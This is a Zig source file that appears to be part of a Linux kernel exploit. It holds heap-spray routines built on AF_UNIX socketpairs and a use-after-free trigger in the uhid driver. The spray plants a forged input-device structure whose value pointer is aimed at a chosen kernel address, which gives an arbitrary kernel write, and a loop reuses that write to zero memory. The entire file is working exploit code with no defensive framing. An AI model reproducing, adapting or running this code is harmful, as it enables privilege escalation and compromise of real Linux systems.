const std = @import("std");
const sys = @import("sys.zig");
const config = @import("config.zig");
const uhid = @import("uhid.zig");

var spray_fd: [config.SPRAY_PAIRS][2]c_int = undefined;

pub fn spraySetup() bool {
    const rcv: c_int = 1048576;
    for (&spray_fd) |*pair| pair.* = .{ -1, -1 };
    var p: usize = 0;
    while (p < config.SPRAY_PAIRS) : (p += 1) {
        spray_fd[p][0] = -1;
        spray_fd[p][1] = -1;
        if (sys.c.socketpair(sys.AF_UNIX, sys.SOCK_STREAM, 0, &spray_fd[p]) < 0) {
            sys.log("[-] socketpair errno={d}\n", .{sys.errno()});
            return false;
        }
        var e: usize = 0;
        while (e < 2) : (e += 1) {
            _ = sys.c.setsockopt(spray_fd[p][e], sys.SOL_SOCKET, sys.SO_RCVBUF, &rcv, @sizeOf(c_int));
            _ = sys.c.setsockopt(spray_fd[p][e], sys.SOL_SOCKET, sys.SO_SNDBUF, &rcv, @sizeOf(c_int));
        }
    }
    return true;
}

pub fn sprayFire(n: usize, buf: []const u8) bool {
    var saved: sys.CpuMask = undefined;
    if (!sys.schedGetAffinity(0, &saved)) return false;
    const per_cpu = n / 8;
    var c: usize = 0;
    while (c < 8) : (c += 1) {
        if (((saved[c / 64] >> @intCast(c % 64)) & 1) == 0) continue;
        var one: sys.CpuMask = std.mem.zeroes(sys.CpuMask);
        one[c / 64] |= @as(u64, 1) << @intCast(c % 64);
        _ = sys.schedSetAffinity(0, &one);
        var i: usize = 0;
        while (i < per_cpu) : (i += 1) {
            const p = i % config.SPRAY_PAIRS;
            const w = sys.c.write(spray_fd[p][0], buf.ptr, config.SPRAY_LEN);
            if (w != config.SPRAY_LEN) {
                sys.log("[-] spray write errno={d}\n", .{sys.errno()});
                _ = sys.schedSetAffinity(0, &saved);
                return false;
            }
        }
    }
    _ = sys.schedSetAffinity(0, &saved);
    return true;
}

pub fn spraySpread(n: usize, ms: i64, buf: []const u8) bool {
    const chunk: usize = 384;
    const chunks = (n + chunk - 1) / chunk;
    var gap_us: i64 = if (chunks > 1) @divTrunc(ms * 1000, @as(i64, @intCast(chunks - 1))) else 0;
    if (gap_us < 1000) gap_us = 1000;
    var ci: usize = 0;
    while (ci < chunks) : (ci += 1) {
        const k = if (ci == chunks - 1) n - chunk * (chunks - 1) else chunk;
        if (k > 0 and !sprayFire(k, buf)) return false;
        if (ci < chunks - 1) sys.sleepUs(gap_us);
    }
    return true;
}

pub fn sprayDrain() void {
    var tmp: [65536]u8 = undefined;
    var p: usize = 0;
    while (p < config.SPRAY_PAIRS) : (p += 1) {
        if (spray_fd[p][1] < 0) continue;
        while (sys.c.recv(spray_fd[p][1], &tmp, tmp.len, sys.MSG_DONTWAIT) > 0) {}
    }
}

pub fn sprayRelease() void {
    var p: usize = 0;
    while (p < config.SPRAY_PAIRS) : (p += 1) {
        if (spray_fd[p][0] >= 0) {
            _ = sys.c.close(spray_fd[p][0]);
            _ = sys.c.close(spray_fd[p][1]);
            spray_fd[p][0] = -1;
            spray_fd[p][1] = -1;
        }
    }
}

fn buildDirectUaf(buf: []u8, profile: *const config.Profile, target: u64, syn_zero: bool) void {
    @memset(buf, 0);
    const evbit: u64 = if (syn_zero) 0x21 else 0x20;
    const swbit: u64 = 1 << 14;
    const sw_state: u64 = 1 << 14;
    std.mem.writeInt(u64, buf[profile.dev_evbit..][0..8], evbit, .little);
    std.mem.writeInt(u64, buf[profile.dev_swbit..][0..8], swbit, .little);
    if (!syn_zero) std.mem.writeInt(u64, buf[profile.dev_sw..][0..8], sw_state, .little);
    std.mem.writeInt(u32, buf[profile.dev_num_vals..][0..4], 0, .little);
    std.mem.writeInt(u32, buf[profile.dev_max_vals..][0..4], 0x1000, .little);
    std.mem.writeInt(u64, buf[profile.dev_vals..][0..8], target, .little);
}

pub fn directUafWriteEx(profile: *const config.Profile, target: u64, spray_n: usize, spread_ms: i64, syn_zero: bool) bool {
    var spray_buf: [config.SPRAY_LEN]u8 = undefined;
    var fd_t: c_int = -1;
    var fd_p: c_int = -1;
    if (!uhid.makePair(&fd_t, &fd_p)) {
        if (fd_t >= 0) _ = sys.c.close(fd_t);
        if (fd_p >= 0) _ = sys.c.close(fd_p);
        return false;
    }
    uhid.uhidDestroy(fd_t);
    buildDirectUaf(&spray_buf, profile, target, syn_zero);
    _ = spraySpread(spray_n, spread_ms, &spray_buf);
    const rep = [2]u8{ 0x02, 0x02 };
    _ = uhid.uhidInputRaw(fd_p, &rep);
    sys.sleepMs(150);
    uhid.uhidDestroy(fd_p);
    _ = sys.c.close(fd_p);
    uhid.uhidDestroy(fd_t);
    _ = sys.c.close(fd_t);
    return true;
}

pub fn directUafWrite(profile: *const config.Profile, target: u64, spray_n: usize, spread_ms: i64) bool {
    return directUafWriteEx(profile, target, spray_n, spread_ms, false);
}

pub fn directUafWriteSyn(profile: *const config.Profile, target: u64, spray_n: usize, spread_ms: i64) bool {
    return directUafWriteEx(profile, target, spray_n, spread_ms, true);
}

pub fn uafClearZero(profile: *const config.Profile, addr: u64, tries: usize, spray_n: usize, spread_ms: i64, tag: []const u8) void {
    var i: usize = 0;
    while (i < tries) : (i += 1) {
        sys.log("[*] {s} clear {d}/{d} at 0x{x}\n", .{ tag, i + 1, tries, addr });
        _ = directUafWriteSyn(profile, addr, spray_n, spread_ms);
        sprayDrain();
    }
}
